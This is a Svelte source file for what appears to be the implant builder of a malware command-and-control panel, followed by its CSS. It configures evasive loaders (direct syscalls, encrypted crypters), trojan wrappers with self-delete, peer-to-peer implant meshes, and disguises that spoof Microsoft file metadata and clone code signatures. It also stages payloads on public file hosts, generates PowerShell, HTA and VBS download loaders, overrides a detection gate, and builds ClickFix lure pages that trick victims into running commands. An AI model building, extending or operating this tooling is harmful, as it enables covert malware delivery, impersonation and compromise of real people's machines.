        <div class="cfg-hint" style="margin-left:1rem">Direct syscalls via runtime SSN extraction. No GetProcAddress in IAT. Halo's Gate hooked-stub fallback.</div>
        {:else if cfg.pe_crypter_loader_type === 'zig'}
        <div class="cfg-hint" style="margin-left:1rem">Native Zig loader: ChaCha20, nibble scatter, NtAlloc via runtime resolution. Different code signatures from C loaders. x64 only.</div>
        {:else if cfg.pe_crypter_loader_type === 'go'}
        <div class="cfg-hint" style="margin-left:1rem">Go runtime loader: donut shellcode execution, inline ChaCha20, nibble scatter, XOR-encoded API names. Unique Go PE signature. x64 only.</div>
        {:else}
        <div class="cfg-hint">ChaCha20-encrypted chunked loader. No BCrypt, no PEB walking, no VirtualAlloc strings. Windows only.</div>
        {/if}
        {/if}
      </section>


      {#if cfg.target_os === 'windows'}
      <section class="cfg-section">
        <div class="cfg-title">TROJAN</div>
        <div class="cfg-row">
          <div class="cfg-field cfg-wide">
            <label>TECHNIQUE</label>
            <select bind:value={trojanTechnique}>
              <option value="">None</option>
              <option value="hollowing">Trojan Wrapper (Drop &amp; Execute)</option>
            </select>
          </div>
        </div>

        {#if trojanTechnique === 'hollowing'}
        <div class="cfg-row">
          <div class="cfg-field cfg-wide">
            <label>UPLOAD LEGIT EXE</label>
            <div style="display:flex;gap:8px;align-items:center">
              <input type="file" accept=".exe" on:change={async (e) => {
                const file = e.target.files[0]; if (!file) return
                trojanUploading = true; trojanUploadMsg = ''
                const fd = new FormData(); fd.append('file', file)
                try {
                  const r = await api('/api/trojan/upload', { method: 'POST', body: fd })
                  if (!r.ok) { const d = await r.json(); trojanUploadMsg = d.detail || 'Upload failed' }
                  else { const d = await r.json(); trojanExeId = d.trojan_id; trojanUploadMsg = `Uploaded: ${file.name}` }
                } catch { trojanUploadMsg = 'Upload error' }
                trojanUploading = false
              }} />
              {#if trojanUploading}<span class="spin" style="font-size:0.7rem">⠿</span>{/if}
              {#if trojanUploadMsg}<span class="tg-note" style="margin:0">{trojanUploadMsg}</span>{/if}
            </div>
          </div>
        </div>
        <div class="cfg-row">
          <div class="cfg-field"><label>PROCESS NAME</label><input type="text" bind:value={trojanSacrificial} placeholder="RuntimeBroker" /></div>
          <div class="cfg-field" style="display:flex;align-items:flex-end;padding-bottom:4px">
            <label class="chk"><input type="checkbox" bind:checked={trojanSelfDelete} /> SELF-DELETE</label>
          </div>
        </div>
        {/if}
      </section>
      {/if}

      {#if cfg.target_os !== 'android'}
      <section class="cfg-section">
        <div class="cfg-title">P2P MESH</div>
        <div class="cfg-row">
          <div class="cfg-field">
            <label>MODE</label>
            <select bind:value={p2pMode} on:change={() => { if (p2pMode === 'child') fetchP2pSessions() }}>
              <option value="none">None</option>
              <option value="parent">Parent (relay for children)</option>
              <option value="child">Child (route through parent)</option>
            </select>
          </div>
          <div class="cfg-field">
            <label>SHARED KEY (hex, blank = auto)</label>
            <input type="text" bind:value={p2pPeerKey} placeholder="auto-generated" maxlength="32" />
          </div>
        </div>
        {#if p2pMode === 'parent'}
        <div class="cfg-row">
          <div class="cfg-field">
            <label>LISTEN PORT</label>
            <input type="number" bind:value={p2pListenPort} min="1" max="65535" />
          </div>
        </div>
        <div class="tg-note" style="margin-left:0">Children connect here. Deploy parent first, then copy the generated peer key from its build_config.json into child builds.</div>
        {/if}
        {#if p2pMode === 'child'}
        <div class="cfg-row">
          <div class="cfg-field">
            <label>PARENT LAN IP</label>
            <input type="text" bind:value={p2pParentHost} placeholder="192.168.1.10" />
          </div>
          <div class="cfg-field">
            <label>PARENT PORT</label>
            <input type="number" bind:value={p2pParentPort} min="1" max="65535" />
          </div>
        </div>
        <div class="cfg-row">
          <div class="cfg-field cfg-wide">
            <label>PARENT SESSION (for topology)</label>
            <select bind:value={p2pParentSessionId}>
              <option value="">— none —</option>
              {#each p2pSessions as s}
              <option value={s.id}>{s.id} ({s.addr})</option>
              {/each}
            </select>
          </div>
        </div>
        <div class="tg-note" style="margin-left:0">This implant has no internet access — it tunnels all traffic through the parent. Paste the peer key from the parent's build_config.json.</div>
        {/if}
      </section>
      {/if}

      {#if cfg.target_os === 'windows'}
      <section class="cfg-section">
        <div class="cfg-title">
          <label class="chk"><input type="checkbox" bind:checked={cfg.disguise_enabled} /> BINARY DISGUISE</label>
        </div>
        {#if cfg.disguise_enabled}
        <div class="cfg-row">
          <div class="cfg-field cfg-wide"><label>COMPANY</label><input type="text" bind:value={cfg.dg_company} placeholder="Microsoft Corporation" /></div>
        </div>
        <div class="cfg-row">
          <div class="cfg-field cfg-wide"><label>DESCRIPTION</label><input type="text" bind:value={cfg.dg_description} placeholder="Windows System Service" /></div>
        </div>
        <div class="cfg-row">
          <div class="cfg-field"><label>PRODUCT NAME</label><input type="text" bind:value={cfg.dg_product_name} placeholder="Microsoft Windows" /></div>
          <div class="cfg-field"><label>INTERNAL NAME</label><input type="text" bind:value={cfg.dg_internal_name} placeholder="svchost" /></div>
        </div>
        <div class="cfg-row">
          <div class="cfg-field"><label>ORIG FILENAME</label><input type="text" bind:value={cfg.dg_original_filename} placeholder="svchost.exe" /></div>
          <div class="cfg-field"><label>COPYRIGHT</label><input type="text" bind:value={cfg.dg_copyright} placeholder="© Microsoft" /></div>
        </div>
        <div class="cfg-row">
          <div class="cfg-field"><label>FILE VERSION</label><input type="text" bind:value={cfg.dg_file_version} placeholder="10.0.26100" /></div>
          <div class="cfg-field"><label>PRODUCT VERSION</label><input type="text" bind:value={cfg.dg_product_version} placeholder="10.0.26100" /></div>
        </div>
        <div class="cfg-row">
          <div class="cfg-field">
            <label>UAC LEVEL</label>
            <select bind:value={cfg.dg_uac_level}>
              <option value="asInvoker">asInvoker</option>
              <option value="highestAvailable">highestAvailable</option>
              <option value="requireAdministrator">requireAdministrator</option>
            </select>
          </div>
        </div>
        <div class="cfg-checks" style="margin-bottom:0.5rem">
          <label class="chk"><input type="checkbox" bind:checked={cfg.dg_manifest} /> EMBED MANIFEST</label>
        </div>
        <div class="cfg-row">
          <div class="cfg-field cfg-wide">
            <label>ICON (.ico)</label>
            <div style="display:flex;gap:8px;align-items:center">
              <input type="file" accept=".ico" on:change={async (e) => {
                const file = e.target.files[0]; if (!file) return
                iconUploading = true; iconUploadMsg = ''
                const fd = new FormData(); fd.append('file', file)
                try {
                  const r = await api('/api/icon/upload', { method: 'POST', body: fd })
                  const d = await r.json()
                  if (d.icon_id) { cfg.dg_icon_id = d.icon_id; iconUploadMsg = `✓ ${d.icon_id}` }
                  else iconUploadMsg = 'Upload failed'
                } catch { iconUploadMsg = 'Upload error' }
                iconUploading = false
              }} />
              {#if iconUploadMsg}<span class="tg-note" style="margin:0">{iconUploadMsg}</span>{/if}
            </div>
          </div>
        </div>
        <div class="cfg-row">
          <div class="cfg-field cfg-wide">
            <label>CLONE SIGNATURE</label>
            <div style="display:flex;gap:8px;align-items:center">
              <input type="file" accept=".exe,.dll,.sys" on:change={async (e) => {
                const file = e.target.files[0]; if (!file) return
                donorUploading = true; donorUploadMsg = ''
                const fd = new FormData(); fd.append('file', file)
                try {
                  const r = await api('/api/donor/upload', { method: 'POST', body: fd })
                  const d = await r.json()
                  if (d.donor_id) { cfg.dg_signature_donor = d.donor_id; donorUploadMsg = `✓ sig=${(d.sig_size/1024).toFixed(1)}KB from ${file.name}` }
                  else donorUploadMsg = d.detail || 'No signature found'
                } catch { donorUploadMsg = 'Upload error' }
                donorUploading = false
              }} />
              {#if donorUploadMsg}<span class="tg-note" style="margin:0">{donorUploadMsg}</span>{/if}
            </div>
          </div>
        </div>
        <div class="cfg-row">
          <div class="cfg-field">
            <label>PAD SIZE (MB)</label>
            <input type="number" min="0" max="500" step="1" bind:value={cfg.dg_pad_size_mb}
              placeholder="0 = disabled" style="width:100px" />
          </div>
          <span class="opt-hint" style="padding-left:0;align-self:center;font-size:0.6rem;color:var(--text-3)">
            Embeds a RCDATA resource to inflate binary size. 0 = disabled.
          </span>
        </div>
        {/if}
      </section>

      {/if}



      {#if quotas && !restrictions.admin}
      <div class="quota-panel">
        {#if quotas.max_builds > 0}
        <div class="quota-row">
          <span class="quota-label">BUILDS</span>
          <div class="quota-bar-wrap">
            <div class="quota-bar" style="width:{Math.min(100, quotas.builds_used / quotas.max_builds * 100)}%"
              class:quota-warn={quotas.builds_used >= quotas.max_builds * 0.8}
              class:quota-full={quotas.builds_used >= quotas.max_builds}></div>
          </div>
          <span class="quota-text">{quotas.builds_used} / {quotas.max_builds}</span>
        </div>
        {/if}
        {#if quotas.max_sessions > 0}
        <div class="quota-row">
          <span class="quota-label">SESSIONS</span>
          <div class="quota-bar-wrap">
            <div class="quota-bar" style="width:{Math.min(100, quotas.sessions_active / quotas.max_sessions * 100)}%"
              class:quota-warn={quotas.sessions_active >= quotas.max_sessions * 0.8}
              class:quota-full={quotas.sessions_active >= quotas.max_sessions}></div>
          </div>
          <span class="quota-text">{quotas.sessions_active} / {quotas.max_sessions}</span>
        </div>
        {/if}
      </div>
      {/if}

      <div class="presets-bar">
        <div class="preset-group">
          <button class="tbtn tbtn-sm" on:click={() => { presetSaveOpen = !presetSaveOpen; presetLoadOpen = false }}>
            SAVE PRESET {presetSaveOpen ? '▲' : '▼'}
          </button>
          {#if presetSaveOpen}
            <div class="preset-dropdown">
              <input class="preset-name-input" bind:value={presetSaveName} placeholder="Preset name…"
                on:keydown={e => e.key === 'Enter' && savePreset()} />
              <button class="tbtn tbtn-sm" on:click={savePreset} disabled={!presetSaveName.trim() || presetSaving}>
                {presetSaving ? '…' : 'SAVE'}
              </button>
              <button class="tbtn tbtn-sm" on:click={() => presetSaveOpen = false}>✕</button>
            </div>
          {/if}
        </div>
        <div class="preset-group">
          <button class="tbtn tbtn-sm" on:click={() => { presetLoadOpen = !presetLoadOpen; presetSaveOpen = false }}>
            LOAD PRESET {presetLoadOpen ? '▲' : '▼'}
          </button>
          {#if presetLoadOpen}
            <div class="preset-dropdown">
              {#if presets.length === 0}
                <span class="preset-empty">No presets saved</span>
              {:else}
                {#each presets as p}
                  <div class="preset-item">
                    <button class="preset-item-name" on:click={() => applyPreset(p)}>{p.name}</button>
                    <button class="preset-del" on:click|stopPropagation={() => deletePreset(p.id)}>✕</button>
                  </div>
                {/each}
              {/if}
            </div>
          {/if}
        </div>
      </div>

      <button class="build-btn build-main" disabled={building} on:click={doBuild}>
        {#if building}
          <span class="spin">⠿</span> BUILDING…
        {:else}
          Build implant
        {/if}
      </button>

      
      {#if logLines.length > 0}
      <div class="build-output">
        <div class="output-head">
          <span>OUTPUT</span>
          {#if buildId && binaryName}
            <button class="dl-btn" on:click={() => dlBuild(buildId, binaryName)} disabled={dlInProgress}>
              {#if dlInProgress}⠿ Downloading…{:else}↓ {binaryName} {#if binarySize}({formatBytes(binarySize)}){/if} · {buildId}{/if}
            </button>
            {#if buildCodesigned}<span class="badge badge-ok" style="font-size:0.68rem;letter-spacing:0.05em">SIGNED</span>{/if}
            {#if cfg.target_os === 'windows' && !buildCodesigned && restrictions.codesign_active}<span class="badge" style="font-size:0.68rem;background:var(--muted-bg,#2a2a2a);color:var(--muted,#888)">UNSIGNED</span>{/if}
            <a class="go-sessions-btn" href="#/dashboard/c2">→ Sessions</a>
          {/if}
        </div>
        <div class="output-body">
          {#each logLines as line, i}
            <div class="log-line"
              class:ok={line.prefix==='+'}
              class:err={line.prefix==='!'}
              class:dim={line.prefix==='*'}
              style="animation-delay:{i*0.02}s">
              <span class="log-pfx">[{line.prefix}]</span>
              {line.text}
            </div>
          {/each}
        </div>
        {#if stagedPayloadUrl}
        <div class="staged-url-row">
          <span class="staged-url-label">PAYLOAD URL</span>
          <code class="staged-url-val">{stagedPayloadUrl}</code>
          <button class="tbtn" on:click={() => navigator.clipboard.writeText(stagedPayloadUrl)}>COPY</button>
        </div>
        {/if}
        {#if detVerdict}
        <div class="staged-url-row">
          <span class="staged-url-label">DETECTION GATE</span>
          <code class="staged-url-val" title={(detVerdict.findings || []).map(f => `+${f.points} ${f.finding}`).join('\n')}>
            {detVerdict.score}/100 {String(detVerdict.level).toUpperCase()}
          </code>
          {#if detVerdict.level !== 'clean' && stagedToken && !detOverride}
          <button class="tbtn" on:click={requestOverride}>OVERRIDE</button>
          {/if}
          {#if detOverride}
          <span class="muted" style="font-size:0.62rem">override: {detOverride}</span>
          {/if}
        </div>
        {/if}
      </div>
      {/if}

      


      {#if stageBuildId}
      <div class="stage-panel">
        <div class="stage-header">
          <span class="stage-title">STAGE & DELIVER</span>
          <span class="stage-desc">{stageBuildId}</span>
          <button class="tbtn" style="margin-left:auto" on:click={() => { stageBuildId = null; stageResult = null }}>CLOSE</button>
        </div>
        <div class="stage-controls">
          <div class="stage-row">
            <span class="stage-label">HOST VIA</span>
            <select class="stage-select" bind:value={stageMethod}>
              <optgroup label="— Public (no account) —">
                <option value="paste.rs">paste.rs (permanent)</option>
                <option value="0x0.st">0x0.st (permanent)</option>
                <option value="catbox">catbox.moe (permanent)</option>
                <option value="litterbox">litterbox (temp: 1h–72h)</option>
                <option value="transfersh">transfer.sh (14d, burn-after-read)</option>
                <option value="tempsh">temp.sh (48h)</option>
                <option value="filebin">filebin.net (7d)</option>
              </optgroup>
              <optgroup label="— Authenticated —">
                <option value="github">GitHub Gist (private)</option>
              </optgroup>
              <optgroup label="— Self-hosted —">
                <option value="gate">Gate (self-host)</option>
              </optgroup>
            </select>
          </div>
          {#if stageMethod === 'github'}
          <div class="stage-row">
            <span class="stage-label">GITHUB PAT</span>
            <input class="stage-input" type="password" bind:value={stageGithubToken}
              placeholder="ghp_... (needs gist scope)" spellcheck="false" />
          </div>
          {/if}
          {#if stageMethod === 'litterbox'}
          <div class="stage-row">
            <span class="stage-label">EXPIRY</span>
            <select class="stage-select" bind:value={litterboxTime}>
              <option value="1h">1 hour</option>
              <option value="12h">12 hours</option>
              <option value="24h">24 hours</option>
              <option value="72h">72 hours</option>
            </select>
          </div>
          {/if}
          {#if stageMethod === 'gate'}
          <div class="stage-row">
            <span class="stage-label">GATE URL</span>
            <input class="stage-input" bind:value={stageGateUrl} placeholder="https://gate.yourdomain.com" spellcheck="false" />
          </div>
          <div class="stage-row">
            <span class="stage-label">GATE TOKEN</span>
            <input class="stage-input" type="password" bind:value={stageGateToken} placeholder="X-Gate-Token value" spellcheck="false" />
          </div>
          {/if}
          <label class="stage-split-toggle">
            <input type="checkbox" bind:checked={stageSplit} />
            SPLIT INTO 5 PARTS
          </label>
          <button class="build-btn stage-btn" disabled={staging || !stageBuildId}
            on:click={doStage}>
            {staging ? 'STAGING...' : stageSplit ? 'STAGE (5 PARTS)' : 'STAGE PAYLOAD'}
          </button>
        </div>

        {#if stageResult}
          {#if stageResult.status === 'error'}
            <div class="stage-error">{stageResult.error}</div>
          {:else if stageResult.split}
            <div class="stage-success">
              <span>Split into {stageResult.n_parts} parts · {formatBytes(stageResult.payload_size)}</span>
              <span class="stage-meta">key: {stageResult.xor_key}</span>
            </div>
            <div class="split-urls">
              {#each stageResult.split_urls as u, i}
              <div class="split-url-row">
                <span class="split-part-label">PART {i + 1}</span>
                <code class="split-url-val">{u}</code>
                <button class="tbtn" on:click={() => copySplitUrl(i)}>
                  {stageSplitCopied[`url_${i}`] ? 'COPIED' : 'COPY'}
                </button>
              </div>
              {/each}
            </div>
            <div class="loader-tabs">
              {#each [
                { key: 'ps_oneliner', label: 'PS Oneliner' },
                { key: 'bash_oneliner', label: 'Bash Oneliner' },
                { key: 'bash_script', label: 'Bash Script' },
              ] as tab}
                <button class="loader-tab" class:active={stageSplitTab === tab.key}
                  on:click={() => stageSplitTab = tab.key}>{tab.label}</button>
              {/each}
            </div>
            <div class="loader-output">
              <div class="loader-bar">
                <button class="tbtn" on:click={() => copySplitField(stageSplitTab)}>
                  {stageSplitCopied[stageSplitTab] ? 'COPIED' : 'COPY'}
                </button>
              </div>
              <pre class="loader-code">{stageResult[stageSplitTab] || ''}</pre>
            </div>
          {:else}
            <div class="stage-success">
              <span>Staged to <code>{stageResult.url}</code></span>
              <span class="stage-meta">{formatBytes(stageResult.payload_size)} · key: {stageResult.xor_key}</span>
            </div>

            <div class="loader-tabs">
              {#each [
                { key: 'powershell', label: 'PowerShell' },
                { key: 'powershell_oneliner', label: 'PS Oneliner' },
                { key: 'cmd', label: 'CMD/Batch' },
                { key: 'c_loader', label: 'C Loader' },
                { key: 'vbs', label: 'VBScript' },
                { key: 'hta', label: 'HTA' },
                { key: 'js', label: 'JScript' },
              ] as tab}
                <button class="loader-tab" class:active={stageLoaderTab === tab.key}
                  on:click={() => stageLoaderTab = tab.key}>{tab.label}</button>
              {/each}
            </div>
            <div class="loader-output">
              <div class="loader-bar">
                <button class="tbtn" on:click={() => copyLoader(stageLoaderTab)}>
                  {stageCopied[stageLoaderTab] ? 'COPIED' : 'COPY'}
                </button>
                {#if stageLoaderTab === 'c_loader'}
                  <button class="tbtn" on:click={downloadCompiledLoader} disabled={compilingLoader}>
                    {compilingLoader ? 'COMPILING…' : 'DOWNLOAD EXE'}
                  </button>
                {/if}
              </div>
              <pre class="loader-code">{stageResult.loaders?.[stageLoaderTab] || ''}</pre>
            </div>
          {/if}
        {/if}
      </div>
      {/if}

      <div class="builds-panel">
        <div class="builds-header">
          <span class="builds-title">BUILDS &amp; TOKENS</span>
          <button class="tbtn" on:click={loadBuilds} disabled={buildsLoading}>
            {buildsLoading ? '…' : '↻ REFRESH'}
          </button>
        </div>

        {#if allBuilds.length === 0}
          <div class="builds-empty">{buildsLoading ? 'Loading…' : 'No builds found.'}</div>
        {:else}
          <div class="builds-scroll">
            <table class="builds-table">
              <thead>
                <tr>
                  <th>BUILD ID</th>
                  <th>NAME</th>
                  <th>TRANSPORT</th>
                  <th>C2 HOST</th>
                  <th>TARGET</th>
                  <th>MODULES</th>
                  <th>BINARY</th>
                  <th>BUILT</th>
                  <th>BUILD TOKEN</th>
                  <th>STATUS</th>
                  <th></th>
                </tr>
              </thead>
              <tbody>
                {#each allBuilds as b}
                <tr class:build-row-expanded={expandedBuildId === b.build_id}>
                  <td class="mono">{b.build_id.replace('implant_','')}</td>
                  <td>{b.name}</td>
                  <td class="mono">{b.transport}</td>
                  <td class="mono small">{b.c2_host || '—'}</td>
                  <td class="mono">{b.target_os}/{b.target_arch}</td>
                  <td class="mods-cell" title={(b.modules||[]).join(', ')}>
                    {(b.modules||[]).slice(0,3).join(', ')}{(b.modules||[]).length > 3 ? ` +${(b.modules||[]).length - 3}` : ''}{(b.modules||[]).length === 0 ? '—' : ''}
                  </td>
                  <td class="small">{b.binary || '—'}{b.binary_size ? ' · '+formatBytes(b.binary_size) : ''}{#if b.build_id === buildId && buildCodesigned} <span class="badge badge-ok" style="font-size:0.65rem">SIGNED</span>{/if}</td>
                  <td class="small">{formatTs(b.built_at)}</td>
                  <td class="mono small token-cell">
                    {#if b.http_token}
                      <span class="token-val" title={b.http_token}>{b.http_token.slice(0,12)}…</span>
                    {:else}
                      <span class="muted">tcp (none)</span>
                    {/if}
                  </td>
                  <td>
                    {#if b.http_token}
                      <span class="badge {b.token_active ? 'badge-ok' : 'badge-dead'}">
                        {b.token_active ? 'ACTIVE' : 'REVOKED'}
                      </span>
                    {:else}
                      <span class="muted">—</span>
                    {/if}
                  </td>
                  <td>
                    <button class="tbtn" title="View full config"
                      on:click={() => expandedBuildId = expandedBuildId === b.build_id ? null : b.build_id}>
                      {expandedBuildId === b.build_id ? '▲ CONFIG' : '▼ CONFIG'}
                    </button>
                    {#if b.binary}
                      {@const fname = b.binary.split('/').pop()}
                      <button class="tbtn" on:click={() => dlBuild(b.build_id, fname)} disabled={dlInProgress}>↓ DL</button>
                    {/if}
                    <button class="tbtn" on:click={() => openStagePanel(b.build_id)}>STAGE</button>
                    <button class="tbtn" title="ClickFix lure page"
                      on:click={() => { clickfixBuildId = clickfixBuildId === b.build_id ? null : b.build_id; clickfixError = '' }}>
                      {clickfixBuildId === b.build_id ? '▲ LURE' : 'LURE'}
                    </button>
                    <button class="tbtn tbtn-danger" on:click={() => deleteBuild(b.build_id)}>DELETE</button>
                  </td>
                </tr>
                {#if clickfixBuildId === b.build_id}
                <tr class="build-config-row">
                  <td colspan="11">
                    <div class="build-config-expand">
                      <div class="clickfix-row">
                        <span class="build-cfg-head">CLICKFIX LURE</span>
                        <input class="cfx-in" type="text" bind:value={clickfixBase}
                          placeholder="http://your-server:8000 — absolute, the command runs outside the browser" />
                        <select class="cfx-in" bind:value={clickfixMode}>
                          <option value="win_r">Win + R</option>
                          <option value="win_x">Win + X, then R</option>
                        </select>
                        <button class="tbtn" disabled={clickfixBusy} on:click={() => makeClickfix(b.build_id)}>
                          {clickfixBusy ? 'BUILDING…' : 'GENERATE & OPEN'}
                        </button>
                      </div>
                      {#if clickfixError}<div class="cfx-err">{clickfixError}</div>{/if}
                      {#if clickfixUrl && clickfixBuildId === b.build_id}
                        <div class="cfx-ok">
                          PAGE READY — <a href={clickfixUrl} target="_blank" rel="noopener">{clickfixUrl}</a>
                        </div>
                      {/if}
                    </div>
                  </td>
                </tr>
                {/if}
                {#if expandedBuildId === b.build_id}
                <tr class="build-config-row">
                  <td colspan="11">
                    <div class="build-config-expand">
                      <div class="build-cfg-grid">
                        <div class="build-cfg-block">
                          <span class="build-cfg-head">TRANSPORT</span>
                          <div class="build-cfg-kv"><span>type</span><code>{b.transport || '—'}</code></div>
                          <div class="build-cfg-kv"><span>c2_host</span><code>{b.c2_host || '—'}</code></div>
                          <div class="build-cfg-kv"><span>c2_port</span><code>{b.c2_port || '—'}</code></div>
                          {#if b.http_port}<div class="build-cfg-kv"><span>http_port</span><code>{b.http_port}</code></div>{/if}
                          {#if b.sleep_interval !== undefined}<div class="build-cfg-kv"><span>sleep_ms</span><code>{b.sleep_interval}</code></div>{/if}
                          {#if b.jitter_percent !== undefined}<div class="build-cfg-kv"><span>jitter_%</span><code>{b.jitter_percent}</code></div>{/if}
                          {#if b.kill_date}<div class="build-cfg-kv"><span>kill_date</span><code>{b.kill_date}</code></div>{/if}
                        </div>
                        <div class="build-cfg-block">
                          <span class="build-cfg-head">TARGET</span>
                          <div class="build-cfg-kv"><span>os</span><code>{b.target_os || '—'}</code></div>
                          <div class="build-cfg-kv"><span>arch</span><code>{b.target_arch || '—'}</code></div>
                          <div class="build-cfg-kv"><span>format</span><code>{b.output_format || '—'}</code></div>
                          <div class="build-cfg-kv"><span>entry</span><code>{b.entry_point || '—'}</code></div>
                          {#if b.hidden !== undefined}<div class="build-cfg-kv"><span>hidden</span><code>{b.hidden}</code></div>{/if}
                          {#if b.static_link}<div class="build-cfg-kv"><span>static</span><code>true</code></div>{/if}
                          {#if b.request_admin}<div class="build-cfg-kv"><span>req_admin</span><code>true</code></div>{/if}
                        </div>
                        <div class="build-cfg-block">
                          <span class="build-cfg-head">EVASION</span>
                          {#if b.ollvm !== undefined}<div class="build-cfg-kv"><span>ollvm</span><code>{b.ollvm}</code></div>{/if}
                          {#if b.api_hashing}<div class="build-cfg-kv"><span>api_hash</span><code>true</code></div>{/if}
                          {#if b.string_obf !== undefined}<div class="build-cfg-kv"><span>str_obf</span><code>{b.string_obf}</code></div>{/if}
                          {#if b.cfg_flatten !== undefined}<div class="build-cfg-kv"><span>cfg_flat</span><code>{b.cfg_flatten}</code></div>{/if}
                          {#if b.pe_crypter}<div class="build-cfg-kv"><span>pe_crypter</span><code>true</code></div>{/if}
                          {#if b.pe_crypter_loader_type}<div class="build-cfg-kv"><span>loader</span><code>{b.pe_crypter_loader_type}</code></div>{/if}
                          {#if b.vm_protect}<div class="build-cfg-kv"><span>vm_protect</span><code>true</code></div>{/if}
                        </div>
                        <div class="build-cfg-block">
                          <span class="build-cfg-head">MODULES ({(b.modules||[]).length})</span>
                          {#each (b.modules||[]) as mod}
                            <span class="build-cfg-mod">{mod}</span>
                          {/each}
                          {#if (b.modules||[]).length === 0}<span class="muted" style="font-size:0.62rem">none</span>{/if}
                        </div>
                      </div>
                      {#if b.http_token}
                      <div class="build-cfg-token-row">
                        <span class="build-cfg-head">BUILD TOKEN</span>
                        <code class="build-cfg-token-full">{b.http_token}</code>
                        <button class="tbtn" style="font-size:0.6rem;padding:1px 6px"
                          on:click={() => navigator.clipboard.writeText(b.http_token)}>Copy</button>
                      </div>
                      {/if}
                    </div>
                  </td>
                </tr>
                {/if}
                {/each}
              </tbody>
            </table>
          </div>
        {/if}
      </div>

    </div>
  </div>
</div>

<style>
  .build-layout {
    display: flex;
    flex: 1;
    overflow: hidden;
  }

  
  .caps-panel {
    width: 300px;
    min-width: 200px;
    max-width: 520px;
    display: flex;
    flex-direction: column;
    flex-shrink: 0;
    overflow: hidden;
    background: var(--bg-2);
  }

  .drag-handle {
    width: 5px;
    background: var(--border);
    cursor: col-resize;
    flex-shrink: 0;
    transition: background 0.15s;
    position: relative;
  }
  .drag-handle::after {
    content: '';
    position: absolute;
    inset: 0 -4px;
  }
  .drag-handle:hover, .drag-handle.dragging { background: var(--accent); }

  .opt-row-col { flex-direction: column !important; align-items: flex-start !important; gap: 4px !important; }
  .opt-row-col .opt-label { min-width: unset; }

  .panel-head {
    display: flex;
    align-items: center;
    justify-content: space-between;
    padding: 0.6rem 0.9rem;
    border-bottom: 1px solid var(--border);
    flex-shrink: 0;
  }
  .panel-title {
    font-family: var(--mono);
    font-size: 0.68rem;
    font-weight: 700;
    letter-spacing: 0.14em;
    color: var(--text);
  }

  .caps-filters {
    padding: 0.5rem 0.6rem;
    border-bottom: 1px solid var(--border);
    flex-shrink: 0;
  }
  .mod-search {
    margin-bottom: 0.4rem;
    font-size: 0.75rem;
  }

  .cat-btns {
    display: flex;
    flex-wrap: wrap;
    gap: 3px;
  }
  .cat-btn {
    padding: 2px 7px;
    font-family: var(--mono);
    font-size: 0.62rem;
    font-weight: 600;
    letter-spacing: 0.08em;
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text-3);
    cursor: pointer;
    border-radius: 4px;
    transition: all 0.12s;
  }
  .cat-btn:hover { color: var(--text-2); border-color: var(--border-h) }
  .cat-btn.active {
    background: rgba(255,255,255,0.06);
    border-color: var(--text-3);
    color: var(--text);
  }

  .mod-list {
    overflow-y: auto;
    flex: 1;
    padding: 4px 0;
  }

  .cat-group { margin-bottom: 4px }
  .cat-header {
    padding: 5px 12px 3px;
    font-family: var(--mono);
    font-size: 0.6rem;
    font-weight: 700;
    letter-spacing: 0.14em;
    border-left: 2px solid;
    margin: 4px 0 2px;
  }

  .mod-card {
    margin: 0 6px 2px;
    border: 1px solid transparent;
    border-radius: 6px;
    padding: 6px 8px;
    cursor: pointer;
    transition: background 0.12s, border-color 0.12s;
    background: transparent;
  }
  .mod-card:hover { background: var(--bg-3); border-color: var(--border) }
  .mod-card.enabled {
    border-color: var(--border-h);
    border-left-width: 2px;
  }

  .mod-row { display: flex; align-items: flex-start; gap: 7px }
  .mod-check {
    color: var(--text-3);
    font-size: 0.75rem;
    line-height: 1.2;
    flex-shrink: 0;
    margin-top: 1px;
    transition: color 0.12s;
  }
  .mod-card.enabled .mod-check { color: var(--text) }
  .mod-info { flex: 1; min-width: 0 }
  .mod-name {
    display: block;
    font-family: var(--mono);
    font-size: 0.75rem;
    font-weight: 600;
    color: var(--text-2);
    transition: color 0.12s;
  }
  .mod-card.enabled .mod-name { color: var(--text) }
  .mod-desc {
    display: block;
    font-size: 0.65rem;
    color: var(--text-3);
    margin-top: 1px;
    line-height: 1.3;
  }

  .expand-btn {
    background: transparent;
    border: 1px solid var(--border);
    color: var(--text-3);
    font-size: 0.6rem;
    padding: 1px 5px;
    cursor: pointer;
    border-radius: 3px;
    font-family: var(--mono);
    flex-shrink: 0;
    transition: border-color 0.12s, color 0.12s;
  }
  .expand-btn:hover { border-color: var(--text-3); color: var(--text-2) }

  .mod-opts {
    margin-top: 7px;
    padding-top: 7px;
    border-top: 1px solid var(--border);
    display: flex;
    flex-direction: column;
    gap: 5px;
  }
  .opt-row-wrap { display: flex; flex-direction: column; gap: 2px }
  .opt-hint { margin: 0; padding-left: 88px; font-size: 0.6rem; color: var(--text-3); opacity: 0.7; }
  .opt-row { display: flex; align-items: center; gap: 8px; min-width: 0 }
  .opt-row input[type="text"] { min-width: 0; flex: 1 }
  .opt-label {
    font-family: var(--mono);
    font-size: 0.6rem;
    color: var(--text-3);
    min-width: 80px;
    width: fit-content;
    flex-shrink: 0;
    text-transform: uppercase;
  }
  .list-input { display: flex; flex-direction: column; gap: 3px }
  .list-row { display: flex; align-items: center; gap: 4px }
  .list-row input { font-family: var(--mono); font-size: 0.68rem; background: var(--bg-2); border: 1px solid var(--border); color: var(--text); padding: 2px 5px; border-radius: 3px; flex: 1 }
  .list-rm { font-size: 0.7rem; background: none; border: 1px solid var(--border); color: var(--text-3); border-radius: 3px; padding: 1px 5px; cursor: pointer; line-height: 1 }
  .list-rm:hover { border-color: var(--red); color: var(--red) }
  .list-add { font-family: var(--mono); font-size: 0.62rem; background: none; border: 1px solid var(--border); color: var(--text-3); border-radius: 3px; padding: 2px 6px; cursor: pointer; align-self: flex-start; margin-top: 1px }
  .list-add:hover { border-color: var(--text-2); color: var(--text) }
  /* fallback transport list */
  .fb-list { display: flex; flex-direction: column; gap: 4px }
  .fb-entry { display: flex; align-items: center; gap: 6px; font-family: var(--mono); font-size: 0.62rem; background: rgba(255,255,255,0.03); border: 1px solid var(--border); border-radius: 3px; padding: 2px 6px }
  .fb-type { color: var(--accent, #60a5fa); font-weight: 600; min-width: 40px }
  .fb-addr { color: var(--text-2); flex: 1 }
  .fb-del { background: none; border: none; color: var(--text-3); cursor: pointer; padding: 0 2px; font-size: 0.7rem; line-height: 1 }
  .fb-del:hover { color: #ef4444 }
  .fb-form { display: flex; flex-wrap: wrap; align-items: center; gap: 4px; padding: 4px 0 }
